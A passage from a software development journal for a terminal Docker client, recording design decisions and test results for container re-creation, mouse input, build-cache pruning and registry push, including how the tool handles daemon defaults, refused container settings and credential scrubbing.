boundary with one consumer.

### G7 — The key re-reads what the dialog claims

`A` runs one command with a 10-second budget: the four lists, the container's inspect, the pair
(`changes.FindPair`), both images, the platform check, the clone and the plan. Unlike the design,
the images are read with `InspectImage`, not `ImageFacts`: it gives the same identity and
platform without the two history reads, and the clone needs the running image's raw
configuration anyway (G15). A pair that cannot move is `NotApplicable` — and is refused at the
key from what the tab already knows, with no request. Refused settings become blockers, so the
dialog opens and names them.

### G8 — The pin is checked before the first step, and again before the create

`Plan` gains `PinRef` and `PinID`; `Execute` inspects `PinRef` before the loop and sends nothing
if it names another image or none. The create step also carries the pin and checks it
immediately before the create, as `checkImagePin` does for an untag: the stop and the rename take
time, and the design's preflight alone would leave a window of that length. The create is sent
by reference, not by ID, so that the new container's `Config.Image` is the tag and its own
Changes tab can compare again; the window between that last check and the create is one request.

### G9 — The confirmation is typed: `recreate`

`TierTyped` with its own word, armed like every confirmation. It stops a running container and
changes its identity before creating another — more than any `y` action — and typing a short
word binds the dialog to the object. *Alternatives:* `y` (too light); the container's name
(compose names are long).

### G10 — The tab offers `A` only when it can be true

The moved verdict, both images' facts, the same platform, the container's inspect, the
container still holding its own name, and no clone refusal. The clone check is cached per
container ID, inspect sequence and daemon defaults. The tab's closing note names the reason when
there is no offer: nothing to change, no other build, no image here, another platform, the
settings it carries, or a set-aside container (G22).

### G11 — Failure is reported, never repaired

`Step.FailNote` is logged after a failed step: what it leaves, in the operator's terms — the
container as it was; stopped under its own name; stopped under the derived name, with the
`docker rename` that gives it back; created but not started. `Plan.SuccessNote` names both
containers. There is no rollback: it would be a second mutation on a daemon that just refused one.

### G12 — The fake and the cross-check carry the wire shape

The fake has `POST /containers/{id}/rename` (204 and the event; 400, 404, 409 as the daemon),
records every new create field, and reports them in inspect, so a re-created container is
re-created again in the plan tests. `scripts/cli-crosscheck.sh` has a re-create section: the
real `docker create` with every carried field and `docker rename`, compared field by field (22
checks). It found a real difference at once: the CLI sends the network `default`, which the fake
did not know (G27).

### G13 — One job; the list updates from events

`re-create container <name>`, one job. Create, rename and start emit events, and the desk's
event-driven refresh updates the list; nothing bespoke was added. The read-only real-daemon check
derives a clone from every container of the machine's daemon and compares the carried fields
with the source document; it sends no create. That is the only real-daemon evidence.

### G14 — Documentation and screens

README's Changes section, Keys table, safety model and "What it does not do" changed; four
screens were captured (`58`–`61`, the dialog and a refusal at 100 and 80 columns).

### G15 — What the old image supplied is left to the new image

Not in the design, and the most important decision of the round. A container's inspect
`Config` is the daemon's *merge* of what the operator asked for and the image's configuration:
on this machine's compose containers it repeats the image's `PATH`, version variables,
`Entrypoint`, `Cmd`, `WorkingDir`, `StopSignal` and labels. Carried verbatim, they would freeze
the old image onto the new one — a new `PATH`, a changed command or version label would never
take effect, which defeats the update. `Clone` therefore also takes the running image's inspect,
and leaves out every environment entry and label whose value is the image's, the command and
entrypoint when they are the image's (following the daemon's rule that the command is inherited
only when no entrypoint was given; an entrypoint cleared by the operator is sent as `[""]`), the
working directory, user and stop signal when they are the image's, each part of the health check
that is the image's, and the image's exposed ports. The dialog lists what is left to the new
image. *Alternatives:* carry verbatim (wrong, as above); compare with the image's variable names
only, as `ImageFacts` holds them (cannot tell an override from the inherited value).
*Consequence:* an operator who set a variable to exactly the image's value gets the new image's
value; README says so.

### G16 — The daemon's defaults are not refusals

A real daemon's inspect reports, for every container, `Runtime: runc`, `IpcMode: private`,
`CgroupnsMode: private`, `ShmSize` 64 MiB, `LogConfig` of its default driver, the default
`MaskedPaths` and `ReadonlyPaths`, and the short ID as `Hostname`. The design's table, read
literally, would refuse every container on this machine. A runtime equal to the daemon's default
(from `/info`), `private` or `shareable` IPC, `private` cgroup namespace (or `host` on cgroup
v1), the default log driver, and a hostname equal to the short ID (or any hostname in the host's
network, where the daemon uses the host's) are therefore not the container's settings. Masked and
read-only paths are ignored: the API is the only way to set them other than
`--security-opt systempaths=unconfined`, which is refused as a security option. Shared memory
is carried as reported, which repeats the default when it is one.

### G17 — Options of the default log driver are carried, never shown

The design refused any non-empty `LogConfig.Config`. The daemon merges its own default log
options into every container's configuration, so on a daemon with `log-opts` every container
would be refused, and the container's options cannot be told apart from the daemon's. They are
carried verbatim with the default driver, and never displayed (they can hold a token). A driver
other than the daemon's default is still refused, naming the driver only.

### G18 — The pinned `HostConfig` and `Config`, field by field

Task 1.8. Every field of moby `api` v1.56.1's `container.Config` and `container.HostConfig`
(with `Resources` embedded), and of an endpoint's `EndpointSettings`:

| Outcome | Fields |
| --- | --- |
| Carried | `Image`, `Entrypoint`, `Cmd`, `Env`, `WorkingDir`, `User`, `Hostname`, `Tty`, `OpenStdin`, `Labels`, `Healthcheck` (with `StartInterval`), `StopSignal`, `StopTimeout`, `ExposedPorts`; `PortBindings`, `RestartPolicy`, `NetworkMode`, `Init`, `ShmSize`, `Memory`, `MemorySwap`, `MemoryReservation`, `NanoCpus`, `CpuShares`, `CpuQuota`, `CpuPeriod`, `CpusetCpus`, `PidsLimit`, `LogConfig` (default driver, G17); inspect's `Mounts` (bind and volume); `Aliases` |
| Refused (design) | `Privileged`; `CapAdd`, `CapDrop`; `Devices`, `DeviceRequests`; `SecurityOpt`; `Runtime`; `Sysctls`, `Ulimits`, `OomKillDisable`, `MemorySwappiness`; `Tmpfs`; `ExtraHosts`, `Dns`, `DnsSearch`, `DnsOptions`, `GroupAdd`, `Links`; `LogConfig.Type`; `ReadonlyRootfs`, `AutoRemove`; `PidMode`, `IpcMode`, `UTSMode`, `UsernsMode`, `CgroupnsMode`, `CgroupParent`; `container:` network mode, `IPAMConfig`; mount types other than bind and volume |
| Refused (added by this review) | **Ports:** `PublishAllPorts`, a host port range. **Process:** `Umask`, `StdinOnce`. **Host overrides:** `Domainname`. **Kernel settings:** `OomScoreAdj`. **Resource limits:** `BlkioWeight` and the four block-I/O device lists, `CpuRealtimePeriod`/`Runtime`, `CpusetMems`, the Windows `CpuCount`, `CpuPercent`, `IOMaximumIOps`, `IOMaximumBandwidth`. **Devices:** `DeviceCgroupRules`. **Runtime:** `Annotations`, `Isolation`, `StorageOpt`. **Namespaces:** `Cgroup`. **Network identity:** `NetworkDisabled`, an endpoint's `Links`, `DriverOpts`, `GwPriority`, a network mode with any other `:` form. **Storage:** `VolumesFrom`, `VolumeDriver`, a mount mode other than `ro`/`rw`/`rprivate` (an SELinux `z`/`Z` relabel among them: a private label belongs to the container it was made for), propagation other than `rprivate`, bind options (non-recursive, create mountpoint, read-only recursion), volume options (no-copy, subpath, driver options) |
| Ignored, with the reason | `AttachStdin`/`Stdout`/`Stderr` (how a client attached, not the container); `ArgsEscaped`, `Shell`, `OnBuild` (image build metadata); `Config.Volumes` (the image's declared volumes; the anonymous volumes they made are carried as mounts); `Binds` (read through inspect's `Mounts`, which includes them); `ContainerIDFile`, `ConsoleSize` (client-side); `MaskedPaths`, `ReadonlyPaths` (G16); `Consistency` (macOS only); an endpoint's `MacAddress` (a set one cannot be told apart from a generated one — README says it is not carried) and its operational fields (`NetworkID`, `EndpointID`, addresses, `DNSNames`) |

Each added family has a test (`TestCloneRefusesTheReviewedFamilies`).

### G19 — Open stdin is carried

Not in the design's list. `docker run -dit image sh` keeps a shell container up only because
stdin stays open; dropped, the re-created container would exit at once. One boolean.

### G20 — An alias that is the old short ID is dropped

Daemons before API 1.45 listed the short ID they add themselves among an endpoint's aliases.
Carried, the new container would answer to the old one's ID.

### G21 — Several networks are attached at create

Every attachment is sent in the create's `NetworkingConfig`, which needs API 1.44. An older
daemon refuses the create, after the rename: the job then says the old container stays stopped
under the derived name and how to rename it back. This is recorded rather than worked around
with connects after the create, which would add steps the dialog would have to list.

### G22 — A container set aside by a re-create is not offered one

After a re-create the old row is still highlighted, under its derived name, and its tab still
compares its image with the tag. `SetAsideName` recognises a name `PreviousName` gave that very
container (by its own short ID), and the tab then says its name belongs to another container
(or, when that name is free, to rename it back first). The plan blocks it too.

### G23 — Daemon strings are escaped in the plan's text

Names, paths, capabilities, runtimes and every other string the dialog draws from the inspect
document go through `escape.Name` and are bounded, as everywhere else the desk draws a daemon's
string.

### G24 — The create form's request is unchanged, byte for byte

`TestCreateFormRequestIsUnchanged` compares the form's request body with the one the previous
engine sent, captured from `HEAD` in a scratch worktree before this round's change. The existing
create tests also pass unchanged.

### G25 — The fake daemon behaves more like the daemon at create

A container created over HTTP now has the image's configuration merged in as the daemon stores it
(request entries first, then the image's), is attached to the networks named (aliases refused on
the default bridge, as the daemon refuses them), and its inspect reports the daemon's defaults
(G16). A port the daemon chose is reported as asked for (`HostPort ""`). Seeded containers are
unchanged, except that `ContainerSpec` gained `Env` so a test can seed a value.

### G26 — `A` is a Details-pane key

As the tab's `Enter` and `c` are. The footer lists `A` only when it is offered and the desk is
not read-only; the help and README name it with the same words, which a test compares.

### G27 — The CLI's `default` network

The real CLI sends `NetworkMode: "default"` and an endpoint named `default`, which the daemon
reads as its bridge. The fake now does too; the cross-check caught it.

## Process

### B12 — No commits were made

The work was done on the branch that was checked out, and nothing was committed: committing
was not asked for. Everything is in the working tree for review. (Rounds four and five likewise.)

### B13 — The binary was not installed into `PATH`

`make build` leaves `bin/docker-desk`; `make install` puts it in `~/go/bin`, which is already
on `PATH`. Writing outside the repository was left as a one-command decision for the owner of
the machine. (`go install` into a scratch directory was verified to work.)

### B25 — Round eleven: `make race` is red on this machine, before and after

`make test` and `make e2e` pass. `go test -race ./...` reports no data race, but fails on
timing-bound tests under the detector's load — on the unchanged `HEAD` too, run the same way
in a clean worktree: there `e2e.TestReadOnlyFlag` and `e2e.TestImageFindings` timed out; with
this round, `ui.TestSearchBarCostsNoRowWhenClosed`, whose two screenshots differ by a live CPU
figure (49.1% → 49.2%) — it fails 4 times in 15 under `-race` on `HEAD` alone. In isolation each
of these passes. Task 6.3 was marked done on that evidence; making those tests independent of
timing is a change of its own.

### B24 — The OpenSpec change is complete but not archived

All tasks are done and the change validates. Archiving — which folds the capability specs into
`openspec/specs/` — is an acceptance step and was left for after review (`/opsx:archive`). The same holds for
round five's `disk-space` change, round seven's `image-packages` change, round eight's
`image-changes` change, round ten's `details-search` change, round eleven's
`image-freshness` change, and round twelve's `repository-browser` change.

### B31 — Round twelve: a race in the Space view's collection, fixed

The full suite once failed `ui.TestRemovalConfirmationStatesWhatItFrees` (*the layers of 1 image
were not read*). `collectSpace` copied the disk-usage job's results and *then* asked whether the
job had finished; a job that wrote its last layers in between was dropped with them. It reads
the job's state first now, so a job seen finished has written everything. Not introduced by
this round (it failed 1 time in 32 here and 0 in 32 on `HEAD`, which is no difference), but
found by it and three lines to fix. It is likely what JOURNAL §44 saw in round ten
(`TestSpaceTotalsAreTheDaemons`, short of the daemon's total), left as found then.

### B32 — Round twelve: `make race` is no redder

`go test -race ./...` passed on the unchanged `HEAD` (a clean worktree) and on this round's tree,
each run alone on the machine: exit 0, no data race reported. One earlier run of this round's
tree, overlapping a `make build`, failed three timing-bound tests outside this round's code
(`ui.TestFloodDoesNotStarveTheDesk`, `ui.TestNothingActsWhileTheDeskCannotBeDrawn`,
`sshtunnel.TestOpenFailsInSSHsOwnWords`); each passed four times in a row under `-race` alone,
and the whole suite passed when rerun. B25's caveat about timing under the detector stands.

### B33 — Round thirteen: no OpenSpec change, no commit, and a suite that is redder under load

The request asked for one pass with decisions recorded rather than asked, so the plan is the X
entries above instead of an OpenSpec change; README and TESTING describe the result. Nothing was
committed (B12). `go build ./...`, `go vet ./...` and `gofmt -l .` are clean.

`go test ./...` is **not** reliably green on this machine with this round, and the cause is not
found. Seven full runs of this round's tree (six with `-count=1`): four passed, three failed —
each time a timing-bound test that is not this round's: `ui` once (an Inspect wrap screen),
`e2e.TestProcessesView` twice (`29-processes`, `30-processes-80x24`) and
`e2e.TestSpace/28-space-80x24-read-only` once, all an 8-second wait for a screen after a filter
typed with keys 15 ms apart. The unchanged `HEAD`, extracted into a scratch folder and run the
same way, passed five of five. Alone, `go test ./internal/e2e/` and `go test ./internal/ui/` each
passed two of two, every new test included. So the failures need the whole suite running at once.
What the round adds to a full run: two small test packages to compile and link and run alongside
the others, about four seconds of headless analyses in `cmd/docker-desk`, four UI benches, and one
more `make sandbox` in `e2e` (its build is cached: 0.3 s). None of these touches the code the
failing tests drive. The likely mechanism is the one K15 met — keys paced for an idle machine
arriving merged under contention — but that is not proven, and five to seven runs cannot rule out
that this round's load is what tips it. Making those waits independent of timing, as B25 also
asks, is a change of its own. The new tests and the touched UI tests pass under `-race`.

### B34 — Round fifteen: what was run, what was found that is not this round's

Nothing was committed (B12); the change is complete and not archived (B24). `go build ./...`,
`go vet ./...` and `gofmt -l .` are clean. No data race was reported in any run. `make race` was
run twice in full: the first passed; the second, after the last UI edits, failed only
`ui.TestSearchBarCostsNoRowWhenClosed` — B25's test whose two screenshots differ by a live CPU
figure — and the `ui` package then passed in full under `-race`. That test fails two in five
under `-race` alone on this tree and two in five on the unchanged `HEAD`. `make test` was run four
times in full: the first failed one test, `e2e.TestComposeDeclared` (below); the other three
passed in full. `make real-readonly-check`, with this round's check
added, passed against this machine's daemon, its objects unchanged (verification.md).

- **`make crosscheck` was red before this round, and is the same three red after it.** The
  unchanged `HEAD`, in a clean worktree, fails `dangling images` (want 2, got 3), `system df
  images` and `system df containers`: `fake-dockerd` seeds more than the figures the script
  expects (an earlier round's `SeedUpstream` and `-changes` images). This round's new section —
  `docker diff` on `shop-web-1`, on a container that wrote nothing, on an unknown one — passes
  (73 checks, 70 passed). Fixing the script's old expectations is a change of its own.
- **`e2e.TestComposeDeclared/44-compose-declared` is intermittent on `HEAD` too**: in back-to-back
  runs it failed once in four on `HEAD` and once in four on this tree, waiting for "1 declared
  only, 1 differs", and once in the first full `make test`. The likely mechanism is in its helper:
  `scrollTo` pages down up to twelve times while the comparison's rows are still arriving, so under
  load it can page past the header line it waits for, and never pages back. Not changed here; the
  rest of `make e2e` passed, and so did this test on every rerun. Likewise
  `e2e.TestSpace`, which B33 found intermittent under load, failed once in a later `make e2e` and
  passed alone and on the rerun (and three of three on `HEAD`).
- **The real daemon's change list has no fixed order**, and `docker diff` prints whatever order its
  call got; the first real-daemon comparison failed on that alone and now compares sorted
  (verification.md). The fake returns its seeded order, which is also the CLI's.
- **`make e2e` rewrote every screen in `docs/screens`**: the new seven, the help screen (it grew
  by the Files section), and 37 others whose only differences are the run's own — the socket path,
  live CPU and memory figures, timestamps. They are kept, as `make e2e` writes them and as round
  fourteen kept its.
- One shell redirection overwrote an existing file (`internal/fakeengine/changes.go`) while
  creating a new one; it was restored from git at once and the new code put in `diff.go`. The
  build broke and was fixed in the same minute; nothing else was touched.

### B35 — Round seventeen: what was run, and what was found that is not this round's

`make build` and `make vet` pass; `gofmt -l` is empty; `go test ./...` passes in full. `make e2e`
was not run (it rewrites every screen); `go test ./internal/e2e -run 'TestCreate$'
-update-screens` wrote only this round's two, `54-create-form` and `55-create-form-80x24`. The
whole e2e package passed twice on this tree and twice on the unchanged `HEAD`, run back to back.

- **`make crosscheck` is the same three red as before** — `dangling images`, `system df images`,
  `system df containers`, on the unchanged `HEAD` in a clean worktree too (B34). This round's
  create section passes all 19 of its checks with the real `docker create` 29.9.3 (89 of 92 in
  all).
- **`e2e.TestProcessesView` failed once**, under a full `go test ./...`, waiting for
  `3 Details: redis-cache`; it passed three of three alone on this tree and on `HEAD`, and in both
  full e2e runs on each. It is the load sensitivity B33 and B34 found in other e2e tests, not a
  change of this round; not changed here.
- **One regression of this round's own was found and fixed**: making every form ignore an Enter
  typed within the arming delay broke `TestSession` and `TestTwoDaemonsOneOverSSH`, whose pull
  forms are typed into and submitted at once. The rule was narrowed to the create and shell forms
  (C5).
- The create was never sent to a real daemon (docs/TESTING.md, round seventeen).
- No commits were made.

### B36 — Round eighteen: what was run, and what was found that is not this round's

`make build` and `make vet` pass; `gofmt -l` is empty; `go test ./...` passes in full, and the
new and changed packages pass under `-race`. `make e2e` was not run (it rewrites every screen);
`go test ./internal/e2e -run 'TestCopyIn$' -update-screens` wrote only this round's two,
`56-copy-in-form` and `57-copy-in-confirm`. `openspec validate container-file-copy` passes.

- **`make crosscheck` is the same three red as before** — `dangling images`, `system df images`,
  `system df containers` — on the unchanged `HEAD` in a clean worktree too (89 passed, 3 failed
  there; B34, B35). This round's `cp` section passes all 10 of its checks with the real
  `docker cp` 29.9.3 (99 of 102 in all).
- **Task 6.3 is half done, on purpose.** It asks for a real-daemon test that copies a file out
  *and back in*, "guarded like the other real-daemon tests". Those are read-only, and the test
  guard refuses any test a read-write connection to a real daemon (B3). The way out was written
  and run (`TestRealDaemonCopyReadOnly`: a symlink and a directory of a running container, the
  desk's copy identical to `docker cp`'s); the way in was not, and the guard was not loosened to
  allow it. The task is left open in `tasks.md` for the owner to decide.
- The design's premises that did not hold are entries of their own: Docker does emit events for
  a copy (W12), a directory's mode cannot be applied before its contents (W13), and this is round
  eighteen (W11).
- Nothing was found broken outside this round. Two test expectations of this round's own were
  wrong and corrected: entries beneath a directory the container added are not drawn (V22 holds),
  and a fast copy's "started" status is replaced by its end before a screen can show it.
- No commits were made.

### B37 — Round nineteen: what was run, and what was found that is not this round's

See docs/TESTING.md, round nineteen, for the commands and their results.

- **`make crosscheck` is the same three red as before** — `dangling images`, `system df images`,
  `system df containers` (B34–B36) — and they were not fixed here. The new re-create section
  passes all 22 of its checks with the real `docker` CLI 29.10.0.
- No re-create was sent to a real daemon: the test guard forbids it (B3). The read-only check
  derives a clone from each of this machine's containers (eight, none differing).
- **`TestRealDaemonReadOnly` fails on this machine, on the unchanged `HEAD` too**: it reads every
  container's logs, and the daemon refuses for a container whose log driver is `none`. Not this
  round's; not changed.
- The design's premises that did not hold are entries of their own: inspect repeats the image's
  configuration (G15); a real daemon's defaults would have been refusals (G16, G17).
- No commits were made.

## Round twenty — the daemon's default mode on a named volume

The request: a review found that the re-create refused every container whose named volume was
mounted without an explicit mode. The change is the OpenSpec change
`fix-recreate-default-volume-mode`: a proposal, a delta to `container-recreation`, a design (H1–H4)
and tasks. It amends round nineteen's closed model; nothing else in that round changes.

**Found:** this machine's Docker 29.10.0 (API 1.57) reports `Mode: "z"` for a named volume
created with `--mount type=volume` and with `-v name:/path`, `"rw"` when the spelling adds
`:rw`, and `""` for an anonymous volume. The daemon sets it in `setBindModeIfNull`
(`daemon/volumes_unix.go:128`) when a named volume has no mode of its own, and the pinned
`moby/api` v1.56.1 documents the same default. `mountModeExtras` read every such `z` as an
SELinux relabel the desk cannot reproduce, so the gate withdrew `A` and the dialog would have
refused with "mount option z". The fake never reported a mode, the unit fixture used `"rw"`,
the cross-check compared no mode, and the read-only check skipped storage once refused, so no
proof could see it.

### H1 — `z` is the daemon's default on a volume; `Z` and bind labels stay refusals

`mountModeExtras` takes the mount type. For a volume it accepts a bare `z` and keeps every other
token's verdict; for a bind both `z` and `Z` stay refusals, and `Z` stays a refusal on a volume.
**Why per type:** the daemon applies `z` only to volumes; on a bind the token is the operator's
choice, and `MountOption` cannot express a relabel. `Z` marks a private label tied to the old
container's MCS label. **Alternatives:** ignore `Mode` for volumes (silently accepts `Z`); read
`HostConfig.Binds` for an explicit mode (the default and an explicit `z` are indistinguishable,
and an API `Mounts` entry carries no mode); treat every `z` as the default (wrong for binds).

### H2 — No mode is carried; no engine change

The clone still produces type, source, destination and read-only. The create sends no mode and
the daemon applies its default again. **Why:** leaving the field unset is the only faithful
representation of "the daemon's default", and a widened field whose only legal value is that
default would add API for no behaviour. **Alternative:** add `Mode` to `engine.MountOption` and
thread it through `createConfig` — still unable to express `Z`, and wider for nothing.

### H3 — The fake reproduces the daemon's default

`fakeengine.MountSpec` gains `Mode`: the create handler records the third part of a `-v`
spelling and leaves a typed `Mounts` entry empty, and `mountPoints` reports `z` for a volume
with no recorded mode, as the daemon does. **Why:** the fake was kinder than the daemon, which
is how the defect survived every fake-based test. **Alternative:** leave the fake alone and prove
the rule from raw fixtures only — cheaper, but the re-create path and the dialog stay blind.

### H4 — The proofs, extended

The clone tables carry a `z` volume and a `ro,z` volume and refuse `Z` on a volume and `z` on a
bind; a plan test creates a container with a named volume through the fake's HTTP create,
inspects it, and runs `Clone`, so it fails if H1 is reverted; the cross-check prints `{{.Mode}}`
for the create and re-create cases; the read-only check logs a refused storage family instead of
passing silently; an end-to-end test re-creates a moved-tag container with a named volume. A
per-mount comparison in the read-only check is not used, because a mount refused for another
reason (propagation, subpath, a driver) would be reported as dropped.

### H5 — Round twenty: what was run, and what was found that is not this round's

See docs/TESTING.md, round twenty, for the commands and their results.

- **`make crosscheck` is the same three red as rounds fifteen to nineteen** — `dangling images`,
  `system df images`, `system df containers` — and they were not touched here. The create and
  re-create sections pass with the new mode columns (121 checks passed).
- **`make real-readonly-check`**: the re-create derivation passes on this machine's eight
  containers; `TestRealDaemonReadOnly` still fails on the unchanged container whose log driver is
  `none` (B37), and was not changed here.
- No re-create was sent to a real daemon. The default mode was read with scratch containers and
  removed again; no volume or container was left behind.
- No commits were made.

## Round twenty-one — the mouse

The request: clicks and the wheel, everywhere the keyboard navigates. The change is the
OpenSpec change `add-mouse-support`: a proposal, a new capability `mouse-support`, a delta to
`mutation-safety`, a design (its D1–D8) and tasks. Nothing it adds can change a daemon.

### N1 — The frame records its own hit map

Every draw site records what it draws, in absolute cells, while drawing it: the pane (first,
so that what is inside wins), the rows of Kinds, List, Events and Jobs, the Details tabs in the
border, the members of the daemon strip, the rows of the Files, Space and Repository views, and
a dialog's box and its menu, picker, daemon, form and path rows. Renderers record relative to
an origin the frame sets before calling them (`Model.org`), and dialog bodies by body line,
placed once the dialog's position is known. The list is built aside and made current only when
the frame is complete; a cached frame keeps it; a resize and quitting drop it. Every hit is
checked against the state when applied (the row key still listed, the tab still the kind's,
the job still there, the event still in the held copy). Recomputing geometry at event time was
rejected: it would duplicate eight renderers' scrolling and drift from the screen. The
Events tail is read with its ring position (`Read` rather than `Tail`) so that a click names
exactly the entry drawn.

### N2 — The pointer navigates; only the keyboard consents

`onMouse` is the one entry point, gated first (`--no-mouse`, too small, no daemon, no frame,
anything but a left press or a vertical wheel notch). It never builds a key message. A click
on a menu entry calls `invokeOn` as Enter does — at most a confirmation or a form opens; a
picker row is chosen on a second click as Enter chooses it, and still meets `armed()`. A
confirmation records no row at all, so no cell of it — prompt, `y` hint, typed word — is a
target, and a daemon-removal question ignores the pointer. There is no path from a mouse event
to `confirmed` or `submitForm`; `TestMouseNeverConfirms` clicks every cell of a `y` and of a
typed confirmation. The wheel calls the movers the keys call (`moveSelection`, `scrollTab`,
`readBack`, `moveJob`, the view cursors), so it never trips the "a key means take over" rules:
it does not drop a plan being prepared nor end a filter. Focus never follows the wheel.

### N3 — `--no-mouse`, and the shell hand-off

`Options.NoMouse` (zero value: on) and `--no-mouse`; `tea.WithMouseCellMotion` (1002 + SGR
1006) is asked for only without it — cell motion, not all motion, since motion is ignored.
Bubble Tea's `RestoreTerminal` after `tea.Exec` re-enables the alternate screen but not the
mouse, so the end of a shell batches `tea.EnableMouseCellMotion`; under `--no-mouse` nothing.
Quitting turns reporting off with the rest of the terminal (Bubble Tea's shutdown).

### N4 — Decisions taken where the plan left room

- **"No request is sent" on a row click** is read as no *mutating* request: highlighting a row
  loads its details (inspect, logs, stats), exactly as moving there with ↓ does, and the spec's
  own scenario says the Details pane follows.
- **Repository**: the view describes the tag the highlight rests on (a manifest request to the
  registry). A highlight placed by the pointer is *not* described (`rb.pointerQuiet`) until a
  key is pressed in the view; the detail says so. This keeps the spec's "a click sends no
  manifest request" literally, and keeps clicking free of third-party traffic.
- **Job viewer**: its text has no rows to select; it scrolls with the wheel and ignores
  clicks, like help.
- **Packages view**: not named by the spec; it takes the pointer as nothing (its routing
  position still stops events reaching the panes under it). Keys remain complete there.
- **Menus, pickers, the daemons dialog**: the wheel moves their selection one row, like
  Kinds; choosing still needs Enter or a second click.
- **The Logs filter** is clickable in its status row, other tabs' search bar in the last row.
- **Compact Details title** (`[Logs] 3/6`): no per-tab targets; a click there focuses the pane.
- **Caret**: always at the end of the text (design D5); no per-character placement.

### N5 — Round twenty-one: what was run

`go test ./...` and `go test -race ./...`; the new tests are `internal/ui/mouse_test.go`
(model messages: map, clicks, gate, dialogs, wheel, views, never-confirms) and
`internal/e2e/mouse_test.go` (SGR on a pty: click, wheel, `--no-mouse`, after a shell), plus
`TestNoMouseFlag` (the sequences a real program writes, with and without the flag). The e2e
tests `TestProcessesView`, `TestRecreateCarriesADefaultVolume` and `TestFilesInTheSandbox`
fail intermittently under the full package run on this machine **on the base commit as well**
(each passes alone); they are timing-sensitive pty waits, not this round's.

## Round twenty-two — reclaiming the build cache

The request: let Space free the build cache it already accounts for. The change is the
OpenSpec change `reclaim-build-cache`: a proposal, deltas to `disk-space` and
`mutation-safety`, a design (its D1–D7) and tasks. It adds the desk's first mutation whose
request acts on a set the daemon chooses, so most of what follows is about saying so.

### B1 — One set-acting engine method, refused twice in read-only mode

`Engine.BuildCachePrune(ctx, all)` sends `POST /build/prune` with only `all` (moby's
`BuildCachePruneOptions{All: all}`): no filter, no reserved/max/min space, no force. The
interface comment no longer claims every mutation names one object; it names this exception.
`readOnlyEngine` refuses it before anything is sent, and the HTTP hook below it refuses the
POST anyway (`TestReadOnlySendsNothing` calls it through both layers). The daemon's
`SpaceReclaimed` is a `uint64`; it is clamped to `MaxInt64` rather than wrapped negative.

### B2 — A preview, not a list of steps

The plan has one step (`OpPruneBuildCache`, `Size` 0) and a display-only
`Plan.BuildCache` preview; `Listed` stays false. The dialog renders the candidates through the
same scrolling list path with the headline "These N were unused at the last account; the
daemon decides the final set:", never "Exactly these N". The **frees** line quotes the
daemon's reclaimable figure as its estimate (the daemon states one figure for unused cache; it
is not adjusted per scope), never a desk sum. `BuildCachePrune` takes the account's time as an
argument — the design's signature had none — so the plan stays a pure function.

### B3 — The account behind it is read fresh, and Tab reads it again

`b` calls `prepareBuildCachePrune`: `GET /system/df` with a 30 s bound, through the same
`planSeq` rule as every preparation, so any key pressed before the answer drops it. The dialog
carries a `rebuild func(*Model, bool) tea.Cmd` (it takes the model rather than closing over
it). Tab replaces the dialog with a new one — typed word empty, arming restarted — and while
recomputing nothing confirms.

### B4 — After the job

Starting the prune moves `changedAt` to now, which marks the Space account (and, being the
desk's single staleness clock, the other Space figures) STALE: conservative, since the engine
changed. `spaceState.pruneJob` remembers the job; `collectSpace` sees it end — succeeded or
refused — and, with Space open, starts a fresh account read. With Space closed, opening it
re-reads, because the account is stale.

The job logs the daemon's deleted count and reclaimed bytes, the deleted IDs (short, escaped,
at most 20, then "… and N more"), every deletion that was not a candidate ("also removed"),
and every candidate the daemon kept. The generic "reclaimed about" line cannot fire: the step
claims no size.

### B5 — Decisions taken where the plan left room

- **The fake's demo seed is unchanged.** The in-use, internal and frontend records live in
  `SeedBuildCacheScopes` (and `fake-dockerd -build-cache-scopes`), so the existing screens,
  `system df` figures and tests keep their numbers. The cross-check runs a second fake with
  them.
- **The fake refuses unknown `/build/prune` parameters** (a filter, a threshold) with 400, so
  a test notices if one is ever sent.
- **The cross-check forces `DOCKER_BUILDKIT=0`.** buildx's docker driver prunes over BuildKit's
  gRPC session, which the fake does not serve; the legacy builder path is the CLI's own client
  for `POST /build/prune`, which is exactly the request the desk sends.
- **Untrusted text is escaped.** Build-cache types and descriptions come from Dockerfiles. The
  new dialog escapes them, and so now does Space's existing build-cache list, which drew them
  raw (`TestBuildCacheLongListScrollsAndIsEscaped`).
- **Pre-existing cross-check drift fixed.** Three expectations predated `SeedUpstream`'s
  images (19 images/3 dangling, 13 containers), and the clone's environment check assumed the
  CLI keeps `-e` order, which this CLI does not; it now checks each entry.
- **A plan with nothing in the default scope** says how many internal/frontend records Tab
  would include; Tab works from it.

## Round twenty-three — pushing one tag to its registry

The request: complete the registry round — send a build that is on the focused daemon back to
the registry its tag names. The change is the OpenSpec change `push-image`: a proposal, deltas
to a new `image-push` capability and to `mutation-safety`, a design (its D1–D7) and tasks. It is
the desk's first request whose effect is outside every daemon it watches, and the first that
carries a credential *to* the daemon; most of what follows is about those two facts.

### P1 — The engine sends one explicit tag, and repeats only what the daemon said

`Engine.PushImage(ctx, ref, registryAuth, progress)` is moby's `ImagePush` with `All: false`, no
platform and **no `PrivilegeFunc`**: a refused credential is reported, never retried with
another. `engine.PushableRef` refuses, before anything is sent, a reference without an explicit
tag (the client library would quietly push `:latest`), one with a digest, and one with spaces
around it. The progress is aggregated like a pull's (`Preparing`/`Waiting`/`Pushing`/`Pushed`/
`Layer already exists`/`Mounted from`), with a per-layer counter that never moves backwards.
The result is the daemon's `aux` record (`Tag`, `Digest`, `Size`), or its final status line
`<tag>: digest: sha256:… size: N`, accepted only when the digest is `sha256:` and 64 lowercase
hex **and the tag is the one sent** — a digest reported for another tag is not this push's.
At most 4096 layers are tracked; a daemon that names more is not believed. **A stream that ends without a digest is an error** ("whether the remote tag moved is not
known"): only the daemon's success report means the tag was written. A cancelled context that
surfaces as a clean EOF is still a cancellation.

`readOnlyEngine.PushImage` returns `ErrReadOnly`; the HTTP hook beneath it refuses the `POST`
too (`TestReadOnlySendsNothing` calls both layers; it caught the first draft, whose error
scrubbing wrapped `ErrReadOnly` into an anonymous error).

### P2 — No credential leaves the engine in a string

Every string the daemon sends back — HTTP error, stream error, status, layer ID, the `aux` tag —
passes through a scrubber holding the encoded `X-Registry-Auth` and every secret field it
decodes to (password, identity token, registry token, `auth`), longest first and whatever
their length, each replaced by `[credential]` (a one-character secret mangles the text; that is
the lesser harm). The returned error's wrapped cause is rebuilt from the scrubbed text, so
`errors.Unwrap` cannot reach the client library's original. This guards against a daemon or a
proxy in front of it that quotes what it was sent (`TestPushImageFailures` makes the fake do
exactly that, in the stream and in an HTTP 401).

### P3 — A push plan is one step with its own executor

